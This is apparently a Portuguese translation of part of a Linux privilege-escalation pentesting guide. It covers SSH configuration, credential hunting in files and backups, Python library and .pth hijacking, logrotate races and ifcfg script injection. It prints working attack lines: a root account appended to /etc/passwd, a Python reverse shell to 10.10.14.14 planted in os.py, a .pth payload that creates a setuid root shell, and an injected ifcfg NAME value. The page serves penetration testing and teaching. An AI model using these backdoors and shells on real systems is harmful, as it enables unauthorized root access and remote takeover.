- **PubkeyAuthentication:** especifica se a autenticação por chave pública é permitida. O padrão é `yes`.
- **PermitEmptyPasswords**: quando a autenticação por senha é permitida, especifica se o servidor permite o login de contas com senhas vazias. O padrão é `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Arquivos de controle de login

Estes arquivos influenciam quem pode fazer login e de que maneira:

- **`/etc/nologin`**: se existir, impede logins de usuários que não sejam root e exibe sua mensagem.
- **`/etc/securetty`**: restringe onde o root pode fazer login (lista de permissões de TTY).
- **`/etc/motd`**: mensagem exibida após o login (pode expor informações sobre o ambiente ou a manutenção).

### PermitRootLogin

Especifica se o root pode fazer login usando SSH. O padrão do OpenSSH upstream é `prohibit-password`; a configuração da distribuição pode substituí-lo. Valores possíveis:

- `yes`: o root pode fazer login usando senha e chave privada
- `without-password` ou `prohibit-password`: o root só pode fazer login com uma chave privada
- `forced-commands-only`: o root só pode fazer login usando uma chave privada e se as opções de comandos forem especificadas
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Autoridades de certificação SSH confiáveis para usuários

`TrustedUserCAKeys` especifica chaves públicas que o sshd confia para assinar certificados de **usuário** . Se a chave privada da CA correspondente puder ser lida por um usuário com menos privilégios, verifique quem pode obter um certificado e com quais nomes de principal de conta ele poderia se autenticar. `AuthorizedPrincipalsFile` ou `AuthorizedPrincipalsCommand` podem restringir os nomes aceitos; se nenhum dos dois estiver configurado, o certificado deverá conter o nome da conta de destino. `PermitRootLogin prohibit-password` bloqueia a autenticação do root por senha, mas ainda pode permitir a autenticação por certificado. A exposição do caminho de uma chave, por si só, não comprova o acesso: confirme o par de chaves pública/privada, as regras `Match` efetivas, a política da conta, a frase secreta da chave, a revogação e os algoritmos de assinatura aceitos. Não inclua bytes de chaves privadas na saída da enumeração. Consulte o [manual de configuração do servidor OpenSSH](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Uma chave privada de CA também pode ser utilizável **sem ser legível** pelo usuário atual se uma regra de delegação de privilégios permitir que esse usuário invoque um [assinador de certificados irrestrito, como `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s), com a identidade do proprietário da chave. Correlacione o comando e os argumentos exatos permitidos com o acesso do usuário do assinador à chave, a CA pública confiável pela configuração efetiva do sshd, o principal aceito para a conta de destino, a validade do certificado e a política de login dessa conta. Um comando de assinatura delegado ou um arquivo de CA confiável, isoladamente, não comprova o acesso a outra conta; não assine um certificado de teste durante a enumeração passiva.

Para o caminho separado de confiança de CA por conta, consulte [Confusão de delimitadores de principal em certificados SSH](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Especifica arquivos que contêm as chaves públicas que podem ser usadas para autenticação de usuários. Pode conter tokens como `%h`, que serão substituídos pelo diretório pessoal. **É possível indicar caminhos absolutos** (iniciados por `/`) ou **caminhos relativos ao diretório pessoal do usuário**. Por exemplo:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Essa configuração indica que, se você tentar fazer login com a chave **privada** do usuário "**testusername**", o SSH comparará a chave pública da sua chave com as chaves localizadas em `/home/testusername/.ssh/authorized_keys` e `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

O encaminhamento do agente SSH permite **usar suas chaves SSH locais em vez de deixar as chaves** (sem frases secretas!) no servidor. Assim, você poderá **saltar** via SSH **para um host** e, a partir dele, **saltar para outro** host **usando** a **chave** localizada no seu **host inicial**.

Você precisa definir esta opção em `$HOME/.ssh.config` assim:

```
Host example.com
  ForwardAgent yes
```

Observe que, se `Host` for `*`, sempre que o usuário se conectar a outra máquina, esse host poderá acessar as chaves (o que é um problema de segurança).

O arquivo `/etc/ssh_config` pode **sobrescrever** esta **opção** e permitir ou negar esta configuração.\
O arquivo `/etc/sshd_config` pode **permitir** ou **negar** o encaminhamento do ssh-agent com a palavra-chave `AllowAgentForwarding` (o padrão é permitir).

Se você encontrar o encaminhamento do agente configurado em um ambiente, leia a página a seguir, pois **talvez seja possível explorá-lo para escalar privilégios**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Arquivos interessantes

### <span class="translation-source-anchor" id="profiles-files"></span>Arquivos de perfil

O arquivo `/etc/profile` e os arquivos em `/etc/profile.d/` são **scripts executados quando um usuário inicia um novo shell**. Portanto, se você puder **escrever ou modificar qualquer um deles, poderá escalar privilégios**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Se encontrar algum script de perfil estranho, verifique se há **detalhes confidenciais** nele.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Arquivos Passwd/Shadow

Dependendo do sistema operacional, os arquivos `/etc/passwd` e `/etc/shadow` podem ter nomes diferentes ou pode haver um backup. Portanto, recomenda-se **encontrar todos eles** e **verificar se você consegue lê-los** para descobrir **se há hashes** nos arquivos:

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Em alguns casos, você pode encontrar **hashes de senhas** no arquivo `/etc/passwd` (ou equivalente).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>/etc/passwd gravável

Primeiro, gere uma senha com um dos seguintes comandos.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Em seguida, adicione o usuário `hacker` e a senha gerada.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Por exemplo: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Agora você pode usar o comando `su` com `hacker:hacker`

Como alternativa, você pode usar as linhas a seguir para adicionar um usuário fictício sem senha.\
AVISO: você pode comprometer a segurança atual da máquina.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

OBSERVAÇÃO: em plataformas BSD, `/etc/passwd` fica em `/etc/pwd.db` e `/etc/master.passwd`; além disso, `/etc/shadow` tem o nome alterado para `/etc/spwd.db`.

Você deve verificar se consegue **escrever em alguns arquivos confidenciais**. Por exemplo, consegue escrever em algum **arquivo de configuração de serviço**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Por exemplo, se a máquina estiver executando um servidor **tomcat** e você puder **modificar o arquivo de configuração do serviço Tomcat em /etc/systemd/,** poderá alterar as linhas:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Seu backdoor será executado na próxima vez que o tomcat for iniciado.

### <span class="translation-source-anchor" id="check-folders"></span>Verifique as pastas

As seguintes pastas podem conter backups ou informações interessantes: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (provavelmente você não conseguirá ler a última, mas tente)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Localização/arquivos próprios incomuns

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Arquivos modificados nos últimos minutos

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>Arquivos de banco de dados SQLite

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Para bancos de dados de aplicativos legíveis, examine os nomes das tabelas e colunas em busca de nomes de usuário e hashes de senha. Encontrar um hash, recuperar a senha correspondente e comprovar que ela é reutilizada em uma conta local são etapas distintas; uma sequência hexadecimal genérica de 32 caracteres não basta para concluir que se trata de MD5 nem que há acesso à conta.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_arquivos history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Se um histórico de shell legível contiver um comando `sudo` seguido de uma linha curta que pareça uma senha, examine manualmente as linhas ao redor. Uma senha digitada no prompt normal do `sudo` não é salva no histórico do shell; uma linha seguinte é apenas uma possível entrada acidental no shell, não uma prova de que seja uma senha válida. O marcador `.sudo_as_admin_successful` registra um uso anterior, não a autorização atual.

### <span class="translation-source-anchor" id="hidden-files"></span>Arquivos ocultos

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Scripts/binários no PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Arquivos da Web**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Cópias de segurança**

Examine os arquivos legíveis dentro dos diretórios de cópias de segurança, bem como os arquivos cujos **nomes** contêm `backup`: um arquivo compactado com nome opaco ou extensão de arquivo criptografado ainda pode expor dados antigos de aplicativos. Um arquivo compactado criptografado é apenas um possível ponto de exposição. A recuperação da senha, a inspeção do conteúdo, a recuperação de um hash de aplicativo e a reutilização dessa senha em uma conta Unix são etapas distintas que precisam ser verificadas; a presença de um hash em um arquivo compactado não comprova que seja possível iniciar sessão localmente.

Cópias de segurança legíveis de máquinas virtuais merecem a mesma análise. Uma configuração `.vbox` do VirtualBox pode identificar imagens `.vdi` anexadas e conter metadados de chaves de disco criptografadas; [A documentação do VirtualBox informa que a chave de dados criptografada é armazenada na configuração da VM](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). A configuração e a imagem precisam estar acessíveis para que seja possível analisar o disco offline. Um volume convidado pode ter sua própria [camada de criptografia LUKS](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), que exige uma chave separada. Mesmo após uma descriptografia autorizada, scripts ou configurações antigos podem conter uma senha; confirme que a credencial ainda é válida para uma conta do host e que a política efetiva de `sudo` permite executar um comando privilegiado antes de classificar isso como uma escalada local. Faça o inventário dos caminhos e das permissões sem copiar, descriptografar ou montar imagens durante a enumeração passiva.

Ao examinar um arquivo compactado legível, liste os nomes dos itens antes de extrair qualquer coisa: ele pode conter arquivos ocultos de autenticação, material de códigos de recuperação ou chaves SSH, mesmo que as cópias ativas estejam protegidas. Os nomes dos arquivos são apenas uma pista; verifique o material e qualquer reutilização de conta separadamente.

Priorize **arquivos compactados legíveis pertencentes a outro usuário** nos diretórios de cópias de segurança, especialmente os pertencentes ao root e aqueles acessíveis por meio de associação a grupos. Um arquivo compactado antigo pode conter uma configuração ou um segredo de autenticação, mesmo quando a cópia ativa está protegida. Para uma interface local de cópias de segurança, como o [Backrest](https://garethgeorge.github.io/backrest/), verifique a conta efetiva do serviço e se um usuário com menos privilégios pode ler sua configuração ou autenticar-se na interface. Os seus [hooks](https://garethgeorge.github.io/backrest/docs/hooks) e a [interface de comandos do restic](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) podem operar com os privilégios de ficheiros e comandos do daemon; um listener de loopback, por si só, não determina o impacto. O `passwordBcrypt` do Backrest é um hash bcrypt codificado em base64 no seu [código de autenticação](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), não uma palavra-passe em texto simples. Confirme a identidade do serviço, a existência de credenciais utilizáveis e o acesso ao plano ou repositório relevante antes de tratar um arquivo ou uma interface expostos como um limite de privilégios.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Ficheiros conhecidos que contêm palavras-passe

Leia o código do [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); ele procura **vários ficheiros possíveis que podem conter palavras-passe**.\
**Outra ferramenta interessante** que pode utilizar para o fazer é o [**LaZagne**](https://github.com/AlessandroZ/LaZagne), uma aplicação de código aberto utilizada para recuperar muitas palavras-passe armazenadas num computador local com Windows, Linux e Mac.

Se `/etc/guacamole/guacamole.properties` puder ser lido, examine as definições de ligação à base de dados `mysql-*`, `postgresql-*` ou `sqlserver-*`. Quando a conta tiver autorização para ler as tabelas JDBC do Guacamole, `guacamole_connection_parameter` poderá conter valores SSH guardados de `username`, `password`, `private-key` ou `passphrase`. Comece pelos IDs das ligações e pelos nomes dos parâmetros; depois, examine apenas as linhas relevantes. Um valor guardado pode ser um token dinâmico ou uma referência a um cofre, e não um segredo reutilizável. Consulte o [esquema JDBC do Guacamole](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) e os [parâmetros de ligação SSH](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

O [gestor de palavras-passe pswm](https://github.com/Julynx/pswm#usage) armazena por predefinição um cofre encriptado em `~/.local/share/pswm/pswm`. Se o cofre de outro utilizador estiver visível, verifique a sua propriedade e se a sua conta consegue realmente lê-lo. O caminho do cofre, por si só, não revela credenciais; recuperar a palavra-passe mestra, encontrar uma palavra-passe de conta reutilizável e confirmar os privilégios dessa conta são etapas distintas.

A [base de dados predefinida do Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) fica em `~/.passpie/`, com um porta-chaves `.keys` e ficheiros de credenciais encriptados `.pass` em diretórios de grupo. Um diretório de base de dados visível é apenas uma pista de caminho: confirme o acesso à chave e à entrada encriptada relevante, qualquer frase-passe mestra necessária e se a credencial recuperada pertence a uma conta com mais privilégios. O Passpie também permite [caminhos personalizados para a base de dados](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), pelo que o caminho predefinido não abrange todos os casos. A enumeração automatizada deve listar metadados sem exportar credenciais nem imprimir material de chaves.

### <span class="translation-source-anchor" id="logs"></span>Registos

Se conseguir ler os registos, poderá encontrar **informações interessantes/confidenciais no seu interior**. Quanto mais estranho for o registo, mais interessante será (provavelmente).\
Além disso, alguns registos de auditoria «**mal**» configurados (com backdoor?) **registos de auditoria** podem permitir-lhe **registar palavras-passe** nos registos de auditoria, conforme explicado nesta publicação: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

Para **ler registos, o grupo** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) será muito útil.

### <span class="translation-source-anchor" id="shell-files"></span>Ficheiros de shell

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Busca de credenciais genéricas/expressões regulares

Também deve procurar arquivos que contenham a palavra "**senha**" no **nome** ou no **conteúdo**, além de procurar IPs e e-mails nos logs ou expressões regulares de hashes.\
Não vou listar aqui como fazer tudo isso, mas, se tiver interesse, você pode conferir as verificações finais que o [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh) executa.

## <span class="translation-source-anchor" id="writable-files"></span>Arquivos graváveis

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Sequestro de bibliotecas Python

Se você sabe **onde** um script Python será executado e **pode gravar nessa pasta** ou **modificar bibliotecas Python**, pode modificar a biblioteca do sistema operacional e inserir uma porta dos fundos nela (se puder gravar no local onde o script Python será executado, copie e cole a biblioteca os.py).

Para **inserir uma porta dos fundos na biblioteca** , basta adicionar a seguinte linha ao final da biblioteca os.py (altere o IP e a PORTA):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Arquivo `.pth` gravável processado por `site.addsitedir()`

Não trate `site.addsitedir(DIR)` como equivalente a `sys.path.append(DIR)`. A função também processa todos os arquivos `*.pth` em `DIR`. Uma linha que comece com `import`, seguida por um espaço ou tabulação, é executada como código Python. As linhas de caminho, por sua vez, são resolvidas relativamente ao diretório do site e adicionadas somente quando ele existe.<sup>[[38]](#references)</sup>

Isso se torna uma escalada de privilégios quando um programa Python autorizado pelo sudo ou com outros privilégios chama `site.addsitedir()` em um diretório gravável pelo usuário atual ou por um dos grupos dele. O código `.pth` é executado enquanto o programa privilegiado configura seu caminho de importação, antes de iniciar sua ação normal.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

O conteúdo executável de `.pth` precisa caber em uma única linha, mas ponto e vírgula permitem várias instruções. Por exemplo, um caminho de execução como root pode criar uma cópia do Bash com setuid; invoque o Bash com `-p` para preservar seu ID efetivo.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

A opção `-S` apenas desativa a inicialização automática de `site` pelo Python. Ela não protege um programa que importa explicitamente `site` e chama `site.addsitedir()`. Remova dos caminhos de importação privilegiados os diretórios graváveis por invasores e exija que o diretório e seus arquivos `.pth` pertençam exclusivamente ao administrador privilegiado, que deve ser o único com permissão de gravação.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Exploração do logrotate

Uma tarefa privilegiada do `logrotate` pode criar uma via para gravar arquivos entre usuários quando, durante a rotação, ela efetivamente rotaciona um log abaixo de um diretório que um usuário com menos privilégios pode substituir ou redirecionar. Um log gravável, por si só, é apenas uma pista. Confirme a regra ativa exata e suas diretivas `create`, `olddir` e `su`; a identidade efetiva do agendador; as permissões de gravação e busca no diretório pai do log; e se a compilação instalada e a política permitem alterar o destino. Além disso, um shell privilegiado posterior precisa carregar o arquivo resultante para que uma gravação em um arquivo de inicialização se torne execução de comandos. Inspecione o agendamento, a regra, a versão/empacotamento e os metadados do caminho, sem acionar uma rotação nem tentar explorar a condição de corrida.

> [!TIP]
> Não trate `3.18.0`, nem qualquer número de versão isoladamente, como um limite para determinar a explorabilidade. O [registro de alterações do projeto original](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) documenta reforços contra diretórios e links simbólicos em várias versões, e as distribuições podem incluir correções retroativamente. O [manual do projeto original](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) recomenda `su` quando o root rotaciona logs em diretórios controlados por usuários sem privilégios; verifique a regra efetiva e o comportamento real.

Mais informações detalhadas sobre a vulnerabilidade podem ser encontradas nesta página: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Você pode explorar esta vulnerabilidade com [**logrotten**](https://github.com/whotwagner/logrotten).

Esta vulnerabilidade é muito semelhante a [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(logs do nginx),** portanto, sempre que descobrir que é possível alterar logs, verifique quem os gerencia e se é possível escalar privilégios substituindo-os por links simbólicos.

### /etc/sysconfig/network-scripts/ (CentOS/Redhat)

**Referência da vulnerabilidade:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Um arquivo `ifcfg-*` é um indício que merece investigação quando um usuário com menos privilégios pode criá-lo ou alterá-lo **e** um caminho privilegiado de ativação de rede lê exatamente esse arquivo. Confirme as permissões efetivas do arquivo e do diretório, a interface selecionada, a implementação instalada de `ifup`/`ifdown` e quem a invoca. Apenas o fato de um arquivo ter permissão de escrita não causa execução. O [guia de rede do RHEL 7 da Red Hat](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) distingue os scripts de rede legados do NetworkManager: este último não aciona, por si só, os primeiros. [A documentação do RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) informa que, por padrão, `ifup`/`ifdown` usam o NetworkManager, enquanto o pacote legado opcional fornece scripts de shell.

Em um sistema que realmente usa scripts legados com privilégios, uma atribuição `ifcfg-*` não citada, carregada pelo shell, como `NAME=`, pode atravessar uma fronteira de execução de código. Verifique o analisador, o valor e o caminho de ativação exatos; não deduza que há interpretação pelo shell com base no nome do arquivo ou na presença do NetworkManager. Um wrapper permitido pelo sudo que grava a entrada do usuário em um arquivo `ifcfg-*` e, em seguida, chama o `ifup` legado oferece um caminho distinto até essa fronteira, mesmo quando o usuário não pode editar o arquivo diretamente.

Por exemplo: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
ONBOOT=yes
DEVICE=eth0
```

(_Observe o espaço em branco entre Network e /bin/id_)

### <span class="translation-source-anchor" id="init-initd-systemd-and-rcd"></span>**init, init.d, systemd e rc.d**

O diretório `/etc/init.d` contém **scripts** para o init do System V (SysVinit), o **sistema clássico de gerenciamento de serviços do Linux**. Ele inclui scripts para `start`, `stop`, `restart` e, às vezes, `reload` serviços. Eles podem ser executados diretamente ou por meio de links simbólicos encontrados em `/etc/rc?.d/`. Uma alternativa nos sistemas Red Hat é `/etc/rc.d/init.d`.

Por outro lado, `/etc/init` está associado ao **Upstart**, um sistema mais recente de **gerenciamento de serviços** introduzido pelo Ubuntu, que usa arquivos de configuração para tarefas de gerenciamento de serviços. Apesar da transição para o Upstart, os scripts SysVinit ainda são usados junto com as configurações do Upstart, graças a uma camada de compatibilidade do Upstart.

**systemd** surge como um gerenciador moderno de inicialização e serviços, oferecendo recursos avançados, como inicialização de daemons sob demanda, gerenciamento de montagem automática e instantâneos do estado do sistema. Ele organiza os arquivos em `/usr/lib/systemd/` para pacotes da distribuição e em `/etc/systemd/system/` para modificações do administrador, simplificando o processo de administração do sistema.<sup>[[21]](#references)</sup>

## <span class="translation-source-anchor" id="other-tricks"></span>Outros truques

### <span class="translation-source-anchor" id="nfs-privilege-escalation"></span>Escalada de privilégios via NFS


{{#ref}}
../../interesting-files-permissions/nfs-no_root_squash-misconfiguration-pe.md
{{#endref}}

### <span class="translation-source-anchor" id="escaping-from-restricted-shells"></span>Escapando de shells restritos


{{#ref}}
../../main-system-information/escaping-from-limited-bash.md
{{#endref}}

### Cisco - vmanage


{{#ref}}
../../../network-services-pentesting/cisco-sd-wan-manager-local-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="android-rooting-frameworks-manager-channel-abuse"></span>Frameworks de root em Android: abuso do canal do gerenciador

Frameworks de root em Android costumam interceptar uma chamada de sistema para expor funcionalidades privilegiadas do kernel a um gerenciador no espaço de usuário. Uma autenticação fraca do gerenciador (por exemplo, verificações de assinatura baseadas na ordem dos descritores de arquivo ou esquemas de senha inadequados) pode permitir que um aplicativo local se passe pelo gerenciador e obtenha privilégios de root em dispositivos já com root. Saiba mais e veja detalhes da exploração aqui:


{{#ref}}
../../../mobile-pentesting/android-app-pentesting/android-rooting-frameworks-manager-auth-bypass-syscall-hook.md
{{#endref}}

## <span class="translation-source-anchor" id="vmware-tools-service-discovery-lpe-cwe-426-via-regex-based-exec-cve-2025-41244"></span>LPE na descoberta de serviços do VMware Tools (CWE-426) via execução baseada em regex (CVE-2025-41244)

A descoberta de serviços baseada em regex no VMware Tools/Aria Operations pode extrair um caminho de binário das linhas de comando dos processos e executá-lo com -v em um contexto privilegiado. Padrões permissivos (por exemplo, usando \S) podem corresponder a ouvintes preparados pelo invasor em locais com permissão de gravação (por exemplo, /tmp/httpd), levando à execução como root (CWE-426, caminho de busca não confiável).<sup>[[27]](#references)</sup>

Saiba mais e veja aqui um padrão generalizado aplicável a outras pilhas de descoberta/monitoramento:

{{#ref}}
../../main-system-information/kernel-lpe-cves/vmware-tools-service-discovery-untrusted-search-path-cve-2025-41244.md
{{#endref}}

## <span class="translation-source-anchor" id="kernel-security-protections"></span>Proteções de segurança do kernel

- [https://github.com/a13xp0p0v/kconfig-hardened-check](https://github.com/a13xp0p0v/kconfig-hardened-check)
- [https://github.com/a13xp0p0v/linux-kernel-defence-map](https://github.com/a13xp0p0v/linux-kernel-defence-map)

## <span class="translation-source-anchor" id="more-help"></span>Mais ajuda

[Binários estáticos do impacket](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="linuxunix-privesc-tools"></span>Ferramentas de escalada de privilégios no Linux/Unix

### <span class="translation-source-anchor" id="best-tool-to-look-for-linux-local-privilege-escalation-vectors-linpeas"></span>**Melhor ferramenta para procurar vetores de escalada local de privilégios no Linux:** [**LinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)

**LinEnum**: [https://github.com/rebootuser/LinEnum](https://github.com/rebootuser/LinEnum)(opção -t)\
**Enumy**: [https://github.com/luke-goddard/enumy](https://github.com/luke-goddard/enumy)\
**Verificação de escalação de privilégios no Unix:** [http://pentestmonkey.net/tools/audit/unix-privesc-check](http://pentestmonkey.net/tools/audit/unix-privesc-check)\
**Verificador de privilégios do Linux:** [www.securitysift.com/download/linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py)\
**BeeRoot:** [https://github.com/AlessandroZ/BeRoot/tree/master/Linux](https://github.com/AlessandroZ/BeRoot/tree/master/Linux)\
**Kernelpop:** Enumerar vulnerabilidades do kernel no Linux e no MAC [https://github.com/spencerdodd/kernelpop](https://github.com/spencerdodd/kernelpop)\
**Mestaploit:** _**multi/recon/local_exploit_suggester**_\
**Sugestor de exploits para Linux:** [https://github.com/mzet-/linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester)\
**EvilAbigail (acesso físico):** [https://github.com/GDSSecurity/EvilAbigail](https://github.com/GDSSecurity/EvilAbigail)\
**Compilação de mais scripts**: [https://github.com/1N3/PrivEsc](https://github.com/1N3/PrivEsc)



## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [0xdf – HTB Planning (escalada de privilégios pela interface do Crontab, reutilização de credenciais do zip -P)](https://0xdf.gitlab.io/2025/09/13/htb-planning.html)
- [2] [0xdf – HTB Era: payload .text_sig forjado para monitor executado pelo cron](https://0xdf.gitlab.io/2025/11/29/htb-era.html)
- [3] [0xdf – Holiday Hack Challenge 2025: desvio do Neighborhood Watch (sequestro do PATH via sudo env_keep)](https://0xdf.gitlab.io/holidayhack2025/act1/neighborhood-watch)
- [4] [alseambusher/crontab-ui](https://github.com/alseambusher/crontab-ui)
- [5] [Escalada básica de privilégios no Linux](https://blog.g0tmi1k.com/2011/08/basic-linux-privilege-escalation/)
